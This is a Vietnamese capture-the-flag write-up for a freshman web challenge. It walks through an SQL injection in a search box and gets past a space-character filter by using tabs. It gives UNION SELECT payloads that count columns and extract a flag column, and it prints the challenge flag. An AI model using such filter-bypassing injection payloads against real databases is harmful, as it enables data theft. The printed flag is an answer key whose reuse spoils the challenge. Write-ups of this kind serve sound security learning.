# SQLi Bypass WAF
| Competition| WannaGame Freshman 2026 |
|:-:|:-:|
| Category | Web Exploitation |
| Vulnerability | SQL Injection |
## Solution
Đọc tên bài là **SQLi Bypass WAF** thì có thể suy nghĩ đến **SQL Injection**

Kiểm thử bằng việc nhập `'` vào ô tìm kiếm thì thấy xuất hiện lỗi cú pháp

<img width="927" height="272" alt="image" src="https://github.com/user-attachments/assets/87cd82e7-a2a7-4334-aa57-42bd4a358c81" />


⟹ Trang web có lỗ hỏng **SQL Injection**

Giải nén file `sqli_bypass_waf.tar` bằng lệnh
```
tar -xvf sqli_bypass_waf.tar
```

Truy cập vào file `app.py` thì thấy flag nằm trong table `users`
```php
cur.execute("""
    CREATE TABLE users (
        id INTEGER PRIMARY KEY,
        username TEXT,
        password TEXT,
        flag TEXT
    )
""")
```
Ta thấy ô tìm kiếm chặn phím **space** nên có thể thay thế bằng phím **tab** vì không chặn `\t`
```python
BLOCKED_WS = [" ", "\n", "\r", "\f", "\v"]
```
  
Sử dụng payload sau với số lượng giá trị `null` tăng dần để kiểm tra số lượng cột của câu truy vấn gốc vì `null` có thể sử dụng cho mọi kiểu dữ liệu

```
'	union  select  null  from	users--
```

Sau khi thử với 4 giá trị `null`  thì trang web hết bị lỗi cú pháp

```
'	union	select	null,null,null,null	from	users--
```

Thử thay cột flag với từng cột trong payload để kiểm tra cột nào có thể hiển thị flag

```
'	union	select	null,null,null,flag	from	users--
```

<img width="965" height="362" alt="image" src="https://github.com/user-attachments/assets/a30bbffa-f69a-4ebc-87bb-260cf018f728" />

## Flag
```
W1{i_miss_kaori}
```
